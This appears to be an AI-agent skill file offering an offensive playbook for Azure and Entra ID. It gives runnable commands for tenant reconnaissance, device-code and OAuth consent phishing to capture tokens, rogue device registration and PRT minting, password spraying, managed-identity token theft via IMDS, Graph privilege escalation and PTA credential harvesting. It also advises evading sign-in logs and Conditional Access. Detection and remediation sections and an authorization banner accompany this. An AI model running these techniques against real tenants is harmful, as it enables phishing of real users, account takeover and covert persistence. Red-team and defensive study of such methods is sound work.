---
name: godmode-azure-entra
description: "Azure and Entra ID (Azure AD) offensive testing for authorized cloud red-team engagements: tenant and directory recon (AADInternals, ROADtools/roadrecon), device-code and OAuth consent phishing to capture tokens and Primary Refresh Tokens, rogue device registration, managed-identity and service-principal abuse, Azure RBAC and directory-role privilege escalation, Microsoft Graph API abuse, and hybrid identity attacks (Entra Connect, Pass-Through Authentication, Seamless SSO). Covers token theft/replay, Conditional Access realities, and sign-in log detection. Load when a tenant, M365, Azure subscription, or Entra ID is in scope, or you hold a token/credential/managed identity and need to recon, phish, escalate, or pivot."
version: "1.2.0"
last_verified: "2026-12-25"
category: cloud
surface: "Microsoft Entra ID (Azure AD) / Azure"
severity: critical
difficulty: advanced
triggers:
  - "azure pentest"
  - "entra id attack"
  - "azure ad attack"
  - "device code phishing"
  - "roadtools roadrecon"
  - "aadinternals"
  - "managed identity abuse"
  - "service principal abuse"
  - "conditional access bypass"
  - "primary refresh token"
  - "illicit consent grant"
  - "entra connect pta seamless sso"
tags:
  - cloud
  - azure
  - entra-id
  - azure-ad
  - identity
  - token-theft
  - phishing
mitre:
  - T1078.004
  - T1528
  - T1550.001
  - T1098.003
  - T1606.002
  - T1621
cwe:
  - CWE-287
  - CWE-269
  - CWE-1390
owasp:
  - "A01:2021"
  - "A07:2021"
capec:
  - CAPEC-98
  - CAPEC-593
  - CAPEC-122
tools:
  - roadtools
  - aadinternals
  - azure-cli
  - microburst
  - graphrunner
  - teamfiltration
  - tokentactics
  - tokensmith
  - entratokenaid
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-cloud-privesc
  - godmode-aws
  - godmode-gcp
authorization: required
sources:
  - title: "dirkjanm/ROADtools"
    url: "https://github.com/dirkjanm/ROADtools"
    kind: tool
  - title: "AADInternals (Dr Nestori Syynimaa)"
    url: "https://aadinternals.com/aadinternals/"
    kind: tool
  - title: "Huntress — M365 device code phishing → rogue Entra ID registrations"
    url: "https://www.huntress.com/blog/device-code-phishing-m365-registrations"
    date: "2026-12"
    kind: research
  - title: "Unit 42 (Palo Alto) — ROADtools misused in cloud attacks"
    url: "https://unit42.paloaltonetworks.com/roadtools-cloud-attacks/"
    date: "2026"
    kind: research
  - title: "Microsoft Security Blog — Defending against evolving identity attack techniques"
    url: "https://www.microsoft.com/security/blog/2025/05/29/defending-against-evolving-identity-attack-techniques/"
    date: "2025-05"
    kind: blog
  - title: "HackTricks Cloud — Azure / Entra ID"
    url: "https://cloud.hacktricks.xyz/pentesting-cloud/azure-security"
    kind: research
  - title: "MITRE ATT&CK — Steal Application Access Token (T1528)"
    url: "https://attack.mitre.org/techniques/T1528/"
    kind: standard
  - title: "Cloud Security Alliance — OAuth device code phishing surge (37x)"
    url: "https://labs.cloudsecurityalliance.org/research/csa-research-note-oauth-device-code-phishing-surge-20260405/"
    date: "2026-04"
    kind: research
  - title: "BleepingComputer — Device code phishing plants rogue devices in 305 Entra tenants"
    url: "https://www.bleepingcomputer.com/news/security/device-code-phishing-campaign-plants-rogue-devices-in-305-entra-tenants/"
    date: "2026-12"
    kind: research
  - title: "TrustedSec — Weaponization of token theft: a red team perspective"
    url: "https://trustedsec.com/blog/weaponization-of-token-theft-a-red-team-perspective"
    kind: research
  - title: "NetSPI — Bypassing Entra Conditional Access via Nested App Authentication"
    url: "https://www.netspi.com/blog/technical-blog/cloud-penetration-testing/"
    kind: research
  - title: "f-bader/TokenTactics v2 — FOCI refresh-token abuse"
    url: "https://github.com/f-bader/TokenTacticsV2"
    kind: tool
  - title: "dafthack/GraphRunner — post-compromise Microsoft Graph toolkit"
    url: "https://github.com/dafthack/GraphRunner"
    kind: tool
  - title: "Elastic Security — Entra ID device-bound PRT replay detection"
    url: "https://www.elastic.co/security-labs/entra-id-oauth-phishing-detection"
    kind: research
---

# Azure & Entra ID — Offensive Testing Methodology

Entra ID (formerly Azure AD) is the identity plane for M365 and Azure, and it is fundamentally **token-driven**: access is a bearer token, a refresh token, or — most valuable — a Primary Refresh Token (PRT) bound to a registered device. Compromise here is less about exploits and more about *getting a token and keeping it*: phishing the device-code flow, tricking a user into consenting to a malicious OAuth app, registering your own device, or abusing a managed identity/service principal that already holds one. Once you have a token, Microsoft Graph is your API to the whole tenant. The defender's main lens is the Entra sign-in logs and Conditional Access — so OPSEC is about looking like a normal sign-in.

> **Authorization:** Phishing real users, registering devices, and granting app consents all modify the tenant and touch real people. Only operate within written scope with the tenant owner's approval, use dedicated test identities where possible, and remove every device/app/role you add. Device-code phishing against real employees requires explicit, documented authorization. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Unauthenticated recon:** validate the tenant, find its ID, federation/managed state, and user-enumeration behavior (AADInternals).
2. **Get a token:** device-code phishing, consent phishing, password/token spray, or harvest from a managed identity/CI.
3. **Authenticated recon:** `roadrecon` to dump the directory graph (users, groups, roles, apps, SPs, CA policies) offline.
4. **Escalate:** directory-role or Azure-RBAC privesc, app/SP credential addition, managed-identity abuse.
5. **Pivot:** Graph → Azure (ARM) → resources; hybrid → on-prem (PTA/Entra Connect) or on-prem → cloud.
6. **Prove impact safely**, revert, and report with Conditional Access / token-hardening fixes.

---

## Reconnaissance & Surface Mapping

```powershell
# Unauthenticated: does the tenant exist, is it managed or federated, what's the tenant ID?
Import-Module AADInternals
Get-AADIntLoginInformation -UserName user@target.com    # managed vs federated, desktop SSO
Get-AADIntTenantID -Domain target.com
Invoke-AADIntReconAsOutsider -DomainName target.com     # domains, MX, federation, DMARC
# User enumeration (valid vs invalid) via login error differential
Invoke-AADIntUserEnumerationAsOutsider -UserName user@target.com
```

```bash
# Endpoints worth noting
#   login.microsoftonline.com  (auth)   graph.microsoft.com (MS Graph)
#   management.azure.com (ARM)   *.sharepoint.com / outlook.office365.com (M365)
```

Decision tree:
- **Managed tenant (cloud auth)** → device-code/consent phishing and spray hit Entra directly.
- **Federated (e.g. ADFS/third-party IdP)** → auth happens on-prem; consider on-prem IdP and token-forging surface.
- **Hybrid (Entra Connect / PTA / Seamless SSO)** → cloud↔on-prem pivots open up (see Hybrid section).

---

## Detection & Triage

All interactive and non-interactive sign-ins land in Entra sign-in logs with device, IP, app, and CA outcome. Before anything intrusive, understand: device-code sign-ins, new-device registrations, and new app consents are all individually visible. Prefer actions that resemble a normal sign-in from a plausible location, and avoid impossible-travel patterns.

---

## Exploitation

### Device-code phishing (high-yield token theft)

The OAuth device-code flow is meant for input-constrained devices: the app shows a code, the user enters it at `microsoft.com/devicelogin` and signs in, and the app polls for a token. Attackers start the flow, send the victim the legit Microsoft URL + code, and when the victim authenticates, the *attacker's* poll receives the tokens — including a refresh token (and often a PRT if a device is involved). The victim sees a genuine Microsoft page, which is what makes it effective. Microsoft tracks actors (e.g. Storm-2372) abusing this.

```powershell
# AADInternals: device-code flow — the Get-AADIntAccessTokenFor* cmdlets take -UseDeviceCode and
# print the user_code + https://microsoft.com/devicelogin, then poll until the target authenticates.
# (There is no Get-AADIntDeviceCode / Get-AADIntAccessTokenWithDeviceCode cmdlet.)
$tokens = Get-AADIntAccessTokenForMSGraph -UseDeviceCode -SaveToCache
```

```bash
# ROADtools roadtx: scriptable device-code and token flows
roadtx devicecode -c <client_id> -r msgraph
roadtx interactiveauth / roadtx gettokens ...        # obtain/refresh/decode tokens
```

### Rogue device registration & PRT abuse

With a refresh token, register an attacker-controlled device into Entra ID (ROADtools `roadtx device`). A registered device can obtain a **PRT**, which grants durable SSO across M365/Azure and, depending on Conditional Access, can satisfy "compliant/joined device" controls. A recent campaign (Huntress, Dec 2026) registered hundreds of attacker devices across 305 tenants after device-code phishing, using ROADtools. **Detection tell:** ROADtools' default device build string is hardcoded — every rogue device reported Windows build `10.0.19041.928`, a useful hunting signal.

```bash
roadtx device -a register -n "Laptop-FIN-07"          # register a device (use token from phishing)
roadtx prt -u user@target.com                          # obtain a PRT for durable SSO
```

### Illicit consent (OAuth app) phishing

Instead of stealing the user's password, trick them into **consenting** to a malicious multi-tenant app requesting Graph scopes (`Mail.Read`, `Files.ReadWrite.All`, `offline_access`). Consent yields a refresh token for those scopes that survives password resets and often MFA.

```bash
# GraphRunner — build/host a consent-grant app, then pillage Graph with the resulting token
# (dafthack/GraphRunner provides Invoke-* cmdlets for consent, search, exfil over Graph)
```

Mitigated by restricting user consent to verified publishers / admin-approval workflows.

### Password/token spray

```bash
# TeamFiltration spray against Entra (respect lockout + ROE). --outpath/--config are required;
# the userlist comes from the config; pace with --sleep-min/--sleep-max (there is no --throttle).
TeamFiltration --outpath ./out --config TeamFiltration.json --spray --passwords pw.txt --sleep-min 120 --sleep-max 200 --shuffle-users
# AADInternals token acquisition for a validated credential:
#   Get-AADIntAccessTokenForAADGraph / ForMSGraph -Credentials $cred
```

Spraying is loud (sign-in log failures, Identity Protection risk events) — one well-chosen password, slow, beats a dictionary.

### Authenticated directory recon (roadrecon)

```bash
roadrecon auth -u user@target.com -p 'password'        # or --device-code / token
roadrecon gather                                        # pull the whole directory via Graph
roadrecon gui                                           # browse users/roles/apps/SPs/CA policies offline
```

This maps your escalation options: who holds `Global Administrator`/`Privileged Role Administrator`, which app registrations you can add credentials to, which CA policies gate what.

### Privilege escalation

- **Directory roles:** if you can reach `Privileged Role Administrator` or an over-scoped admin, grant yourself `Global Administrator`.
- **Application / service-principal abuse:** if you can add credentials (`Application.ReadWrite.All`, or owner of an app), add a client secret/cert to a *highly-privileged* SP (e.g. one with Graph `RoleManagement.ReadWrite.Directory`) and authenticate as it — a classic SP-privesc to tenant takeover.
- **Azure RBAC:** `Owner`/`User Access Administrator` on a subscription → assign yourself roles; `Contributor` on a VM → run commands as its managed identity.
- **Managed identity abuse:** from a compromised Azure resource (VM/Function/App Service), hit the local IMDS to mint a token for the resource's managed identity:
```bash
# System-assigned managed identity token from inside an Azure VM/resource
curl -s -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
# -> use the token against ARM; if the MI has Contributor/Owner, escalate across the subscription
```

### Graph API abuse

With a Graph token you read/modify the tenant: enumerate users/roles, read mail/files, add app credentials, create users, assign roles.
```bash
curl -s -H "Authorization: Bearer $TOKEN" https://graph.microsoft.com/v1.0/me
curl -s -H "Authorization: Bearer $TOKEN" https://graph.microsoft.com/v1.0/directoryRoles
# Add a password credential to an app you can edit (privesc if the SP is privileged):
#   POST /applications/{id}/addPassword   (GATE THIS)
```

### Hybrid identity attacks

- **Entra Connect server:** a high-value on-prem box — compromising it can expose the sync account (directory write) and, in some configs, credential material; it bridges on-prem AD and the tenant.
- **Pass-Through Authentication (PTA):** AADInternals can backdoor a PTA agent to harvest cleartext credentials as users authenticate (`Install-AADIntPTASpy`, in the companion **AADInternals-Endpoints** module) — on-prem foothold → cloud credential capture.
- **Seamless SSO (`AZUREADSSOACC$`):** the computer account's Kerberos key can be used to forge Silver Tickets for the SSO endpoint, enabling cloud impersonation from on-prem.

These are the bidirectional bridges: cloud compromise can reach on-prem and vice-versa.

---

## Command Arsenal

The commands above cover the common path. The **full, copy-paste arsenal** — the well-known first-party/**FOCI** client IDs, outsider recon (AADInternals/OIDC metadata), every token-acquisition path (device-code via AADInternals/roadtx/TokenTactics/TokenSmith/EntraTokenAid, consent via GraphRunner, spray via TeamFiltration), rogue device + PRT (`roadtx device/prt`), authenticated recon (roadrecon, az CLI, Graph SDK), the directory-role / app-SP / Azure-RBAC / managed-identity privesc set, the managed-identity IMDS dance (VM vs App Service endpoints), Graph API abuse, and the hybrid (Entra Connect / PTA / Seamless SSO / Golden SAML) kit — is in [`arsenal.md`](arsenal.md). Load it when you need the full set.

Token-tooling selection guide:
- **FOCI refresh-token exchange** (one RT → many first-party tokens): TokenTactics v2 — the Microsoft Authentication Broker client (`29d9ed98-...`) is the Storm-2372 favourite because its RT enables device registration → PRT.
- **Device-code flow, scriptable:** roadtx / AADInternals; **TokenSmith** (Go) adds an Intune-CA-bypass option and feeds GraphRunner/roadrecon.
- **Graph post-compromise (search/exfil/consent-app):** GraphRunner.
- **Offline directory map:** roadrecon gather + gui.

## Bypass Playbook

Conditional Access bypass surfaces (device-code where CA only gates interactive web; MFA-satisfied **FOCI RT**/PRT replay; client-ID swap to a weaker-CA app; rogue compliant-device; legacy/ROPC; trusted-location/platform; **Nested App Authentication**, NetSPI) and sign-in/audit-log-aware operation (including token-protection/CAE realities and Identity Protection scoring) are in [`bypasses.md`](bypasses.md).

Highest-signal detection fields to keep in mind while operating:
```text
SigninLogs:  authenticationProtocol = deviceCode ; originalTransferMethod = deviceCodeFlow
AuditLogs:   "Register device" (ROADtools default OS build 10.0.19041.928) ;
             "Consent to application" ; "Update application – Certificates and secrets" ; "Add member to role"
```

---

## Current Techniques & Recent CVEs

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| 2026-05 | **EvilTokens device-code phishing-as-a-service** (Telegram, Feb 2026) → ~37x surge in device-code phishing pages | Any tenant without CA on device-code flow | Commoditized; AI-assisted lures ("GhostCode") (CSA / Push Security / Coralogix) |
| 2026-12 | **Device-code phishing → ROADtools rogue device registration** at scale (400+ devices, 305 tenants) | Tenants without CA on device-code/registration | Rogue devices default to build `10.0.19041.928`; PRT survives password reset → remove devices first (Huntress; BleepingComputer) |
| 2025-02+ | **Storm-2372 — Microsoft Authentication Broker client-ID abuse** (`29d9ed98-...`) | Cloud + hybrid identities | RT from the broker client registers an attacker device and mints a PRT (Microsoft; Volexity UTA0355) |
| ongoing | **FOCI family-refresh-token exchange** — one MFA-satisfied RT → tokens for other first-party clients (Graph, ARM, …) | Any tenant | TokenTactics v2; ~16/600 first-party clients are FOCI (Troopers22; SciTePress) |
| 2026 | **TokenSmith** (Go) token generator with an **Intune Conditional-Access bypass** option; feeds GraphRunner/roadrecon | CA relying on device compliance | Lowers the bar for CA-aware token theft (Jumpsec; PT Security) |
| ongoing | **Nested App Authentication CA bypass** | App-to-app / brokered auth | CA policies bypassable via NAA brokered token flows (NetSPI) |
| ongoing | **Illicit consent grants** for durable, MFA-surviving Graph access | Tenants allowing user consent | Restrict to verified publishers / admin approval (GraphRunner) |
| ongoing | **Managed identity abuse via IMDS** inside Azure resources | VMs/Functions with over-privileged MI | Mint ARM/Key Vault/Graph tokens → subscription escalation; App Service uses `IDENTITY_HEADER`/`IDENTITY_ENDPOINT` not 169.254.169.254 (HackTricks Cloud) |
| ongoing | **PTASpy / Seamless SSO Silver Ticket / Golden SAML** hybrid pivots | Entra Connect PTA / Seamless SSO / ADFS | On-prem ↔ cloud credential capture/impersonation (AADInternals) |

Verify any CVE against Microsoft's advisory; most Entra findings are configuration/identity-flow abuses, not CVEs. Defenders increasingly ship token-protection/CAE and device-bound-PRT-replay detection (Elastic) — don't assume stolen tokens are durable.

---

## Proving Impact (Safe PoC)

- Use **dedicated test accounts** for phishing demonstrations where the ROE allows; show one captured token and a single benign Graph read (`/me`, directory role list) rather than mailbox exfiltration.
- For device registration, register one clearly-named test device and **delete it** at teardown; record its object ID.
- For SP/role privesc, add a clearly-labeled temporary credential, demonstrate the elevated call, then **remove the credential/role**.
- For managed identity, show the token can be minted and that the MI *has* Contributor — don't mass-modify resources.
- Screenshot sign-in log entries + token scopes with timestamps. Document and revert every device/app/consent/role.

---

## Detection / Defender View

- **Sign-in logs (`SigninLogs`):** device-code authentications — field `authenticationProtocol = deviceCode` and `originalTransferMethod = deviceCodeFlow` — especially from odd IPs; impossible travel; legacy-auth or unusual/first-party client IDs (watch the Auth Broker `29d9ed98-...`); non-interactive sign-ins with replayed tokens.
- **Rogue device signal:** device OS build `10.0.19041.928` (ROADtools default), bursts of registrations, devices registered right after a device-code sign-in; `AuditLogs` "Register device"/"Add device".
- **Device-bound PRT replay:** first-party-app PRT redeemed from an unusual IP (Elastic detection) — a signal that token-protection/CAE should catch.
- **Consent:** new enterprise-app / service-principal consents, especially multi-tenant apps requesting broad Graph scopes; audit log `Consent to application`.
- **Privilege changes:** `Add member to role`, `Add app role assignment`, `Update application – Certificates and secrets`, new owners on privileged apps/SPs.
- **Managed identity:** ARM activity from a resource's MI that deviates from its workload norm.
- **Hybrid:** PTA agent anomalies, unexpected `AZUREADSSOACC$` usage, Entra Connect sync-account changes.
- **Tools:** Microsoft Entra ID Protection risk detections, Defender for Cloud Apps, and KQL hunting over `SigninLogs`/`AuditLogs`.

## Remediation

- **Conditional Access:** block the device-code flow where not needed; require compliant/hybrid-joined devices and phishing-resistant MFA (FIDO2) for privileged roles; restrict by location.
- **Restrict user consent** to verified publishers + admin-consent workflow; review existing enterprise apps/SP credentials.
- **Device registration controls:** restrict who can join/register devices; require MFA to register; monitor new registrations.
- **Least privilege + PIM:** just-in-time privileged roles; minimize standing Global Admins; separate admin accounts; cloud-only admins.
- **Managed identities:** scope to least privilege; avoid Contributor/Owner on workloads; use user-assigned MIs with tight RBAC.
- **Hybrid:** treat Entra Connect as Tier-0; harden/monitor PTA agents and Seamless SSO; rotate `AZUREADSSOACC$` key.
- **Token hygiene:** short token lifetimes, Continuous Access Evaluation (CAE), and **token protection / device-bound tokens** to defeat RT/PRT replay; revoke sessions on risk.
- **FOCI awareness:** a single MFA-satisfied refresh token redeems tokens for many first-party clients — treat any RT theft as full-scope; prefer phishing-resistant MFA + token protection over trusting MFA-once.
- **Incident order matters:** a PRT **survives a password reset** — on compromise, *remove rogue devices first*, then call `revokeSignInSessions` (or admin session-revocation), then reset credentials. Resetting first leaves the attacker's PRT valid.

## Engagement Cheatsheet

```bash
# 1. outsider recon
Invoke-AADIntReconAsOutsider -DomainName target.com
# 2. token via device-code (authorized target / test user)
roadtx devicecode -c <client_id> -r msgraph         # or AADInternals: Get-AADIntAccessTokenForMSGraph -UseDeviceCode
# 3. authenticated directory map
roadrecon auth --device-code && roadrecon gather && roadrecon gui
# 4. escalate: add SP credential / grant role / abuse managed identity (gate + revert)
# 5. managed identity token inside an Azure resource
curl -s -H "Metadata: true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
# 6. prove impact with a benign Graph read; delete devices/apps/roles; report CA fixes
```

## Pitfalls & OPSEC

- Device-code and consent phishing hit **real users** — only against authorized/test identities, documented.
- Spraying trips Identity Protection and lockout — go slow, single password, respect ROE.
- Rogue devices and new app credentials are persistent backdoors and are logged — always delete them; the `10.0.19041.928` build gives you away anyway.
- Tokens expire; refresh tokens can be revoked by CAE/session revocation — don't assume durability.
- Conditional Access may silently block your token's use for a resource even though auth "succeeded" — check CA outcome in the flow.
- Hybrid pivots (PTA/Entra Connect) touch on-prem Tier-0 — coordinate carefully; blast radius is large.

## Key References

- MITRE ATT&CK T1078.004 (cloud accounts), T1528 (steal app access token), T1550.001 (app access token), T1098.003 (additional cloud roles), T1606.002 (forge SAML), T1621 (MFA request generation); CWE-287/269/1390; OWASP A01/A07:2021; CAPEC-98/593/122.
- dirkjanm/ROADtools — https://github.com/dirkjanm/ROADtools ; AADInternals — https://aadinternals.com/aadinternals/
- Huntress — device code phishing → rogue registrations — https://www.huntress.com/blog/device-code-phishing-m365-registrations
- Unit 42 — ROADtools misused in cloud attacks — https://unit42.paloaltonetworks.com/roadtools-cloud-attacks/
- Microsoft — Defending against evolving identity attacks — https://www.microsoft.com/security/blog/2025/05/29/defending-against-evolving-identity-attack-techniques/
- CSA — OAuth device-code phishing surge (37x) — https://labs.cloudsecurityalliance.org/research/csa-research-note-oauth-device-code-phishing-surge-20260405/ ; BleepingComputer — rogue devices in 305 tenants — https://www.bleepingcomputer.com/news/security/device-code-phishing-campaign-plants-rogue-devices-in-305-entra-tenants/
- TrustedSec — Weaponization of token theft — https://trustedsec.com/blog/weaponization-of-token-theft-a-red-team-perspective ; TokenTactics v2 — https://github.com/f-bader/TokenTacticsV2 ; GraphRunner — https://github.com/dafthack/GraphRunner
- NetSPI — Conditional Access bypass via Nested App Authentication; Elastic — device-bound PRT replay detection — https://www.elastic.co/security-labs/entra-id-oauth-phishing-detection
- HackTricks Cloud — Azure — https://cloud.hacktricks.xyz/pentesting-cloud/azure-security
- Companion files in this skill: [`arsenal.md`](arsenal.md) (full command/token-tooling set), [`bypasses.md`](bypasses.md) (Conditional Access bypass + sign-in-log evasion).
